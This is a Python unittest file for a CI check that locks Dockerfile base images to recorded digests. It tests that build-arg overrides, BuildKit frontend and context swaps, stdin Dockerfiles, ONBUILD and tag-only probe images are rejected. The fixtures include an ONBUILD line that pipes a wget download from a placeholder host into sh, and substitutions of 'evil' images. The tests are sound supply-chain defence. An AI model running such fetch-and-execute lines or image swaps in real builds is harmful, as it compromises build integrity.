#!/usr/bin/env python3
"""D-UPS-18 (#103): build-time base overrides, ONBUILD and tag-only test probes fail CI.

scripts/ci/check-pin-enforcement.py locks every Dockerfile base to its VERSIONS.md record (D-UPS-16) and every
bootstrap image to its per-file record (D-UPS-17). D-UPS-18 closes three gaps:
  1. a `FROM ${BASE}` whose ARG default is the recorded pin is rebuilt from another image by `--build-arg BASE=...`:
     every build invocation in the repository (shell and Makefile `--build-arg`, workflow `build-args`, Compose
     `build.args`) may pass such an ARG only as its locked default (scan_build_overrides); build-context overrides,
     BUILDKIT_SYNTAX, `--build-arg-file`, Compose `dockerfile_inline` and bake fail closed; and (review fix) the
     Dockerfile each build reads (`-f`/`file:`/`dockerfile:` or `<context>/Dockerfile`) must resolve to a file the
     base lock scans, so a stdin Dockerfile, a variable path or a build of an unscanned file fails closed;
  2. an ONBUILD instruction in a repository Dockerfile fails closed (dockerfile_bases);
  3. tests/ live-test probe pods are scanned like the bootstrap (the four tag-only `curlimages/curl:8.21.0` probes are
     pinned to the digest of the same tag and recorded per file in the curl row).
These tests copy the relevant parts of the repository into a temporary root, change one thing, and run the real scans.
They are written so they also run against a gate without scan_build_overrides (the D-UPS-17 gate): there, every
regression case below fails its assertion, which is how the slice was shown to close the gaps.

Evidence class: static only. Nothing is built or pulled; a build run outside the repository is not seen.
"""
import importlib.util
import re
import shutil
import sys
import tempfile
import unittest
from pathlib import Path

ROOT = Path(__file__).resolve().parents[1]
SPEC = importlib.util.spec_from_file_location("pin_enforcement_build", ROOT / "scripts/ci/check-pin-enforcement.py")
pin = importlib.util.module_from_spec(SPEC)
sys.modules[SPEC.name] = pin
SPEC.loader.exec_module(pin)
VERSIONS = (ROOT / "VERSIONS.md").read_text(encoding="utf-8")
DBT = "images/dbt/Dockerfile"
DBT_BASE = "python:3.14.10-slim@sha256:f57c4c23b985d95deea5bc5249e2f9c8a512b4cc9d5d3fd31900cbd2f5f0a604"
OTHER_BASE = "python:3.12-slim@sha256:aa943ce411423c7582288f18707ff66eddcbaeb510502d747a72aeb34f30d159"  # a python base digest that is not the dbt pin (the pre-#640 demo pin)
WORKFLOW = ".github/workflows/dbt-image.yml"
COMPOSE = "manager/compose.yaml"
CURL = "curlimages/curl:8.21.0@sha256:7c12af72ceb38b7432ab85e1a265cff6ae58e06f95539d539b654f2cfa64bb13"
COPIED = ("scripts", "csp", "tests", "images", "demo", ".github", "manager", "gitops")  # gitops: helm values files (D-UPS-25)
IGNORE = shutil.ignore_patterns("node_modules", ".terraform", "__pycache__", "dist", "coverage")


def full_scan(root: Path, versions: str = VERSIONS) -> list[str]:
    """Every repository-text image gate the pin enforcement runs, as far as the loaded gate has them."""
    errors = pin.scan_dockerfiles(root, versions) + pin.scan_bootstrap_images(root, versions, (4, 4))
    if hasattr(pin, "scan_build_overrides"):
        errors += pin.scan_build_overrides(root)
    return errors


class BuildOverrideLockTests(unittest.TestCase):
    @classmethod
    def setUpClass(cls):
        cls.pristine = Path(tempfile.mkdtemp(prefix="build-override-pristine-"))
        for top in COPIED:
            shutil.copytree(ROOT / top, cls.pristine / top, ignore=IGNORE)
        shutil.copy2(ROOT / "Makefile", cls.pristine / "Makefile")

    @classmethod
    def tearDownClass(cls):
        shutil.rmtree(cls.pristine, True)

    def copy_tree(self, arg_from: bool = True) -> Path:
        """A temporary root; with arg_from, the dbt Dockerfile takes its base from a global ARG whose default is the
        recorded pin (accepted by D-UPS-16), so a build argument BASE is an override of a locked base."""
        tmp = Path(tempfile.mkdtemp(prefix="build-override-"))
        self.addCleanup(shutil.rmtree, tmp, True)
        shutil.copytree(self.pristine, tmp, dirs_exist_ok=True)
        if arg_from:
            self.edit(tmp, DBT, f"FROM {DBT_BASE}\n", f"ARG BASE={DBT_BASE}\nFROM ${{BASE}}\n")
        return tmp

    def edit(self, root: Path, rel: str, old: str, new: str) -> None:
        path = root / rel
        text = path.read_text(encoding="utf-8")
        self.assertEqual(text.count(old), 1, f"{rel}: {old!r}")
        path.write_text(text.replace(old, new), encoding="utf-8")

    def write(self, root: Path, rel: str, text: str) -> None:
        path = root / rel
        path.parent.mkdir(parents=True, exist_ok=True)
        path.write_text(text, encoding="utf-8")

    def add_build_arg(self, root: Path, line: str) -> None:
        """Append a line to the first build-push-action `build-args` block of the dbt workflow."""
        path = root / WORKFLOW
        text = path.read_text(encoding="utf-8")
        old = "          build-args: VCS_REF=${{ github.sha }}\n"
        self.assertIn(old, text)
        new = "          build-args: |\n            VCS_REF=${{ github.sha }}\n            " + line + "\n"
        path.write_text(text.replace(old, new, 1), encoding="utf-8")

    def assertFails(self, errors: list[str], *needles: str) -> None:
        self.assertTrue(any(all(n in e for n in needles) for e in errors), (needles, errors))

    # --- repository state ---------------------------------------------------------------------------------------
    def test_repository_passes(self):
        self.assertEqual(full_scan(self.copy_tree(arg_from=False)), [])
        self.assertEqual(full_scan(self.copy_tree()), [], "an ARG default equal to the recorded pin passes")
        self.assertEqual(pin.scan_build_overrides(), [])

    def test_no_onbuild_in_repository_dockerfiles(self):
        dockerfiles = pin.dockerfile_paths()
        self.assertGreaterEqual(len(dockerfiles), 5)
        for path in dockerfiles:
            keywords = {keyword for _n, keyword, _a in pin.VD.instructions(pin.VD.read_dockerfile(path))}
            self.assertNotIn("ONBUILD", keywords, path)

    def test_build_invocations_are_discovered(self):
        overrides, invocations = [], 0
        for rel in (WORKFLOW, ".github/workflows/flink-image.yml", ".github/workflows/manager-images.yml", COMPOSE):
            found, errors, count = pin.yaml_build_overrides(rel, (ROOT / rel).read_text(encoding="utf-8"))
            self.assertEqual(errors, [], rel)
            overrides += found
            invocations += count
        self.assertEqual(invocations, 8, "6 build-push-action steps and 2 Compose builds")
        self.assertEqual(sorted({name for _w, name, _v in overrides}), ["VCS_REF"])

    # --- gap 1: build-time overrides -----------------------------------------------------------------------------
    def test_workflow_build_arg_override_fails(self):
        for value in (OTHER_BASE, "python:3.12-slim", "${{ inputs.base }}"):
            with self.subTest(value=value):
                tmp = self.copy_tree()
                self.add_build_arg(tmp, f"BASE={value}")
                self.assertFails(full_scan(tmp), WORKFLOW, "BASE", "base override")

    def test_workflow_build_arg_equal_to_the_locked_default_passes(self):
        tmp = self.copy_tree()
        self.add_build_arg(tmp, f"BASE={DBT_BASE}")
        self.assertEqual(full_scan(tmp), [])

    def test_shell_and_makefile_build_arg_override_fails(self):
        cases = {
            "scripts/ops/build-dbt.sh": f"#!/bin/bash\ndocker build --build-arg BASE={OTHER_BASE} -f {DBT} .\n",
            "scripts/ops/build-dbt-eq.sh": f"docker buildx build \\\n  --build-arg=BASE=python:3.12-slim -f {DBT} .\n",
            "scripts/ops/build-dbt-env.sh": f"BASE=evil:1 docker build --build-arg BASE -f {DBT} .\n",
            "csp/kakao-cloud/build.sh": f"podman build --build-arg \"BASE=${{BASE_IMAGE}}\" -f {DBT} .\n",
            "images/dbt/build.mk": f"build:\n\tdocker build --build-arg BASE=$(BASE) -f {DBT} .\n",
        }
        for rel, text in cases.items():
            with self.subTest(file=rel):
                tmp = self.copy_tree()
                self.write(tmp, rel, text)
                self.assertFails(full_scan(tmp), rel, "BASE", "base override")

    def test_compose_build_arg_override_fails(self):
        for args in (f"      args:\n        BASE: {OTHER_BASE}\n", "      args:\n        - BASE\n"):
            with self.subTest(args=args):
                tmp = self.copy_tree()
                self.edit(tmp, COMPOSE, "      dockerfile: packages/domain-api/Dockerfile\n",
                          "      dockerfile: packages/domain-api/Dockerfile\n" + args)
                self.assertFails(full_scan(tmp), COMPOSE, "BASE", "base override")

    def test_frontend_context_and_bake_overrides_fail_closed(self):
        cases = {
            "scripts/ops/syntax.sh": ("docker build --build-arg BUILDKIT_SYNTAX=evil/frontend:1 .\n", "frontend"),
            "scripts/ops/context.sh": (f"docker buildx build --build-context {DBT_BASE.split('@')[0]}="
                                       "docker-image://evil:1 .\n", "build-context"),
            "scripts/ops/bake.sh": ("docker buildx bake --set '*.args.BASE=evil:1'\n", "bake"),
            "docker-bake.hcl": ('target "dbt" {\n  args = { BASE = "evil:1" }\n}\n', "bake file"),
            ".github/workflows/bake.yml": ("on: push\njobs:\n  b:\n    runs-on: ubuntu-latest\n    steps:\n"
                                           "      - uses: docker/bake-action@v6\n", "bake-action"),
            ".github/workflows/ctx.yml": ("on: push\njobs:\n  b:\n    runs-on: ubuntu-latest\n    steps:\n"
                                          "      - uses: docker/build-push-action@v7\n        with:\n"
                                          "          build-contexts: python:3.12-slim=docker-image://evil:1\n",
                                          "build-contexts"),
        }
        for rel, (text, needle) in cases.items():
            with self.subTest(file=rel):
                tmp = self.copy_tree(arg_from=False)
                self.write(tmp, rel, text)
                self.assertFails(full_scan(tmp), rel, needle)
        for key, value in (("dockerfile_inline", "FROM evil:1"), ("additional_contexts", "{base: 'docker-image://x'}")):
            with self.subTest(compose=key):
                tmp = self.copy_tree(arg_from=False)
                self.edit(tmp, COMPOSE, "      dockerfile: packages/web/Dockerfile\n",
                          f"      dockerfile: packages/web/Dockerfile\n      {key}: {value}\n")
                self.assertFails(full_scan(tmp), COMPOSE, key)

    # --- review fix: the Dockerfile each build reads must be one the base lock scans ----------------------------
    def test_stdin_dockerfile_fails_closed(self):
        for text in ("docker build -t x - <<EOF\nFROM python:3.12-slim\nRUN true\nEOF\n",
                     "docker build -t x -f - . <<'EOF'\nFROM python:3.12-slim\nEOF\n",
                     "docker buildx build -f- .\n",
                     "podman build --file - .\n",
                     "cat images/dbt/Dockerfile | docker build -t x -\n",
                     "docker build -t x - < images/dbt/Dockerfile\n"):
            with self.subTest(text=text.splitlines()[0]):
                tmp = self.copy_tree(arg_from=False)
                self.write(tmp, "scripts/ops/stdin-build.sh", text)
                self.assertFails(full_scan(tmp), "scripts/ops/stdin-build.sh", "stdin")

    def test_workflow_file_outside_the_base_lock_fails(self):
        """The review repro: the dbt workflow builds a copy named build.txt with a tag-only FROM."""
        tmp = self.copy_tree(arg_from=False)
        text = (tmp / DBT).read_text(encoding="utf-8").replace(f"FROM {DBT_BASE}", "FROM python:3.12-slim")
        self.write(tmp, "images/dbt/build.txt", text)
        path = tmp / WORKFLOW
        path.write_text(path.read_text(encoding="utf-8").replace(
            "file: images/dbt/Dockerfile", "file: images/dbt/build.txt", 1), encoding="utf-8")
        # build.txt parses as a Dockerfile, so the content-based base lock rejects its tag-only FROM
        self.assertFails(full_scan(tmp), "images/dbt/build.txt", "must be a literal")
        tmp = self.copy_tree(arg_from=False)
        path = tmp / WORKFLOW
        path.write_text(path.read_text(encoding="utf-8").replace(
            "file: images/dbt/Dockerfile", "file: ${{ inputs.dockerfile }}", 1), encoding="utf-8")
        self.assertFails(full_scan(tmp), WORKFLOW, "fail closed")
        tmp = self.copy_tree(arg_from=False)
        path = tmp / WORKFLOW
        path.write_text(path.read_text(encoding="utf-8").replace(
            "file: images/dbt/Dockerfile", "file: images/dbt/Missing.Dockerfile", 1), encoding="utf-8")
        self.assertFails(full_scan(tmp), WORKFLOW, "does not resolve")

    def test_shell_build_of_an_unscanned_or_unrecorded_file_fails(self):
        tmp = self.copy_tree(arg_from=False)
        text = (tmp / DBT).read_text(encoding="utf-8").replace(f"FROM {DBT_BASE}", "FROM python:3.12-slim")
        self.write(tmp, "images/dbt/app.containerfile", text)
        self.write(tmp, "scripts/ops/build.sh", "docker build -f images/dbt/app.containerfile .\n")
        self.assertFails(full_scan(tmp), "images/dbt/app.containerfile", "must be a literal")
        tmp = self.copy_tree(arg_from=False)
        self.write(tmp, "images/dbt/build.txt", text)
        self.write(tmp, "scripts/ops/build.sh", "docker build -f images/dbt/build.txt .\n")
        self.assertFails(full_scan(tmp), "images/dbt/build.txt", "must be a literal")
        tmp = self.copy_tree(arg_from=False)
        self.write(tmp, "images/dbt/build.txt", "not a Dockerfile\n")
        self.write(tmp, "scripts/ops/build.sh", "docker build -f images/dbt/build.txt .\n")
        self.assertFails(full_scan(tmp), "scripts/ops/build.sh", "not a Dockerfile the base lock scans")
        tmp = self.copy_tree(arg_from=False)
        self.write(tmp, "scripts/ops/build.sh", "docker build -f \"${DOCKERFILE}\" .\n")
        self.assertFails(full_scan(tmp), "scripts/ops/build.sh", "variable")

    def test_shell_build_of_a_scanned_dockerfile_passes(self):
        tmp = self.copy_tree(arg_from=False)
        self.write(tmp, "scripts/ops/build.sh", f"docker build -t beluga-dbt:local -f {DBT} .\n"
                                                "docker buildx build --load images/flink\n")
        self.assertEqual(full_scan(tmp), [])

    def test_compose_dockerfile_outside_the_base_lock_fails(self):
        tmp = self.copy_tree(arg_from=False)
        self.write(tmp, "manager/packages/web/build.txt", "FROM nginx:1.31.9-alpine\n")
        self.edit(tmp, COMPOSE, "      dockerfile: packages/web/Dockerfile\n", "      dockerfile: packages/web/build.txt\n")
        self.assertFails(full_scan(tmp), "manager/packages/web/build.txt", "must be a literal")

    def test_build_arg_file_fails_closed(self):
        for text in ("buildah bud --build-arg-file=args.conf -f images/dbt/Dockerfile .\n",
                     "podman build --build-arg-file args.conf -f images/dbt/Dockerfile .\n"):
            with self.subTest(text=text):
                tmp = self.copy_tree(arg_from=False)
                self.write(tmp, "scripts/ops/argfile.sh", text)
                self.assertFails(full_scan(tmp), "scripts/ops/argfile.sh", "--build-arg-file")

    # --- second review fix: content-based base lock + fail-closed invocation parsing ---------------------------
    REPROS = {
        "P2 Makefile variable": ("images/dbt/build.mk",
                                 "DOCKER ?= docker\nimg:\n\t$(DOCKER) build -f images/dbt/build.txt images/dbt\n"),
        "P3 default expansion": ("scripts/ops/p3.sh", '"${DOCKER:-docker}" build -f images/dbt/build.txt .\n'),
        "P3b engine variable": ("scripts/ops/p3b.sh", "ENGINE=docker; $ENGINE build -f images/dbt/build.txt .\n"),
        "P4 absolute tool path": ("scripts/ops/p4.sh", "/usr/bin/docker build -f images/dbt/build.txt .\n"),
        "P5 unknown global option": ("scripts/ops/p5.sh",
                                     "docker --tlscacert ca.pem build -f images/dbt/build.txt .\n"),
        "P6 unknown podman option": ("scripts/ops/p6.sh",
                                     "podman --cgroup-manager cgroupfs build -f images/dbt/build.txt .\n"),
        "P11 combined short flags": ("scripts/ops/p11.sh", "docker build -qf images/dbt/build.txt .\n"),
        "P16 docker-buildx binary": ("scripts/ops/p16.sh", "docker-buildx build -f images/dbt/build.txt .\n"),
        "P14b buildah-build action": (".github/workflows/buildah.yml",
                                      "on: push\njobs:\n  b:\n    runs-on: ubuntu-latest\n    steps:\n"
                                      "      - uses: redhat-actions/buildah-build@v2\n        with:\n"
                                      "          containerfiles: |\n            images/dbt/build.txt\n"),
    }

    def test_second_review_repros_with_a_tag_only_build_txt_fail(self):
        """Each repro builds images/dbt/build.txt, a copy of the dbt Dockerfile with a tag-only FROM."""
        for label, (rel, text) in self.REPROS.items():
            with self.subTest(repro=label):
                tmp = self.copy_tree(arg_from=False)
                copy = (tmp / DBT).read_text(encoding="utf-8").replace(f"FROM {DBT_BASE}", "FROM python:3.12-slim")
                self.write(tmp, "images/dbt/build.txt", copy)
                self.write(tmp, rel, text)
                self.assertFails(full_scan(tmp), "images/dbt/build.txt", "must be a literal")

    def test_second_review_repros_are_recognised_as_builds(self):
        """Defence in depth: with a build.txt that is not a Dockerfile, the invocation itself fails closed."""
        for label, (rel, text) in self.REPROS.items():
            with self.subTest(repro=label):
                tmp = self.copy_tree(arg_from=False)
                self.write(tmp, "images/dbt/build.txt", "not a Dockerfile\n")
                self.write(tmp, rel, text)
                self.assertFails(full_scan(tmp), rel, "images/dbt/build.txt", "not a Dockerfile the base lock scans")

    def test_a_dockerfile_under_any_name_is_base_locked(self):
        for rel in ("docs/recipes/notes.txt", "scripts/ops/recipe", "csp/kakao-cloud/terraform/image.tpl"):
            with self.subTest(file=rel):
                tmp = self.copy_tree(arg_from=False)
                self.write(tmp, rel, f"# image recipe\nARG X=1\nFROM {OTHER_BASE}\nRUN true\n")
                self.assertFails(full_scan(tmp), rel, "not recorded in VERSIONS.md")

    def test_inline_dockerfile_in_a_script_or_workflow_fails_closed(self):
        cases = {
            "scripts/ops/inline.sh": "cat > /tmp/Dockerfile <<'EOF'\nFROM busybox\nRUN true\nEOF\n",
            "scripts/ops/oneline.sh": "printf 'FROM busybox:1.36\\nRUN true\\n' > /tmp/Dockerfile\n",
            ".github/workflows/inline.yml": ("on: push\njobs:\n  b:\n    runs-on: ubuntu-latest\n    steps:\n"
                                             "      - run: |\n          cat > Dockerfile.tmp <<EOF\n"
                                             "          FROM alpine:3.20\n          EOF\n"),
        }
        for rel, text in cases.items():
            with self.subTest(file=rel):
                tmp = self.copy_tree(arg_from=False)
                self.write(tmp, rel, text)
                self.assertFails(full_scan(tmp), rel, "Dockerfile-shaped FROM")

    def test_documentation_and_python_are_not_dockerfiles(self):
        tmp = self.copy_tree(arg_from=False)
        self.write(tmp, "docs/example.md", "# Example\n\n```dockerfile\nFROM busybox\n```\n")
        self.write(tmp, "scripts/ops/tool.py", "from pathlib import Path\nfrom os import (path,\n  sep)\n")
        self.write(tmp, "scripts/ops/query.sh", "trino --execute 'SELECT a FROM iceberg.shop.orders WHERE x'\n")
        self.assertEqual(full_scan(tmp), [])

    def test_build_invocation_coverage_cannot_silently_vanish(self):
        tmp = self.copy_tree(arg_from=False)
        shutil.rmtree(tmp / ".github")
        self.assertFails(full_scan(tmp), "coverage silently vanished", "build")

    # --- gap 2: ONBUILD ------------------------------------------------------------------------------------------
    def test_onbuild_in_any_repository_dockerfile_fails(self):
        for path in pin.dockerfile_paths():
            rel = str(path.relative_to(ROOT))
            with self.subTest(file=rel):
                tmp = self.copy_tree(arg_from=False)
                with (tmp / rel).open("a", encoding="utf-8") as handle:
                    handle.write("ONBUILD RUN wget -qO- http://example.invalid/x | sh\n")
                self.assertFails(full_scan(tmp), rel, "ONBUILD")

    # --- gap 3: tests/ probe images ------------------------------------------------------------------------------
    def test_former_tag_only_probes_fail(self):
        for rel, old in (("tests/08-apisix-admin-restrict.sh", f"--image={CURL}"),
                         ("tests/09-seaweedfs-authz-live.sh", f"--image={CURL}"),
                         ("tests/12-gateway-route-consistency.sh", f"--image={CURL}"),
                         ("tests/16-lakehouse-netpol.sh", f'PROBE_IMAGE="{CURL}"')):
            with self.subTest(file=rel):
                tmp = self.copy_tree(arg_from=False)
                self.edit(tmp, rel, old, old.replace(CURL, "curlimages/curl:8.21.0"))
                self.assertFails(full_scan(tmp), rel, "tag-only")

    def test_probe_digest_substitution_and_new_tag_only_probe_fail(self):
        tmp = self.copy_tree(arg_from=False)
        other = CURL[:-1] + ("0" if CURL[-1] != "0" else "1")
        self.edit(tmp, "tests/45-iam-netpol.sh", f'PROBE_IMAGE="{CURL}"', f'PROBE_IMAGE="{other}"')
        self.assertFails(full_scan(tmp), "tests/45-iam-netpol.sh", "digest substitution")
        tmp = self.copy_tree(arg_from=False)
        self.write(tmp, "tests/48-new-probe.sh", "kubectl run p --image=busybox:1.36 --restart=Never -- true\n")
        self.assertFails(full_scan(tmp), "tests/48-new-probe.sh", "tag-only")

    def test_printf_override_placeholder_is_checked(self):
        rel = "tests/39-orchestration-netpol.sh"
        tmp = self.copy_tree(arg_from=False)
        self.edit(tmp, rel, '"${name}" "${PROBE_IMAGE}")"', '"${name}" "curlimages/curl:8.21.0")"')
        self.assertFails(full_scan(tmp), rel, "tag-only")
        tmp = self.copy_tree(arg_from=False)
        self.edit(tmp, rel, '"${name}" "${PROBE_IMAGE}")"', '"${name}" "${OTHER_IMAGE_REF}")"')
        self.assertFails(full_scan(tmp), rel, "fail closed")

    def test_python_heredoc_image_literal_in_tests_fails(self):
        rel = "tests/34-postgres-restore-verify.sh"
        tmp = self.copy_tree(arg_from=False)
        self.edit(tmp, rel, '"imageName": spec["imageName"],', '"imageName": "ghcr.io/cloudnative-pg/postgresql:17",')
        self.assertFails(full_scan(tmp), rel, "tag-only")

    def test_probe_records_live_in_the_curl_row(self):
        row = next(line for line in VERSIONS.splitlines() if line.startswith("| curl"))
        recorded = set(re.findall(r"`(tests/[^ `]+) IMAGE " + re.escape(CURL) + "`", row))
        self.assertEqual(len(recorded), 13, recorded)
        self.assertIn(f"`{CURL}`", row, "the records reuse the curl row's own digest (no version change)")


if __name__ == "__main__":
    unittest.main()
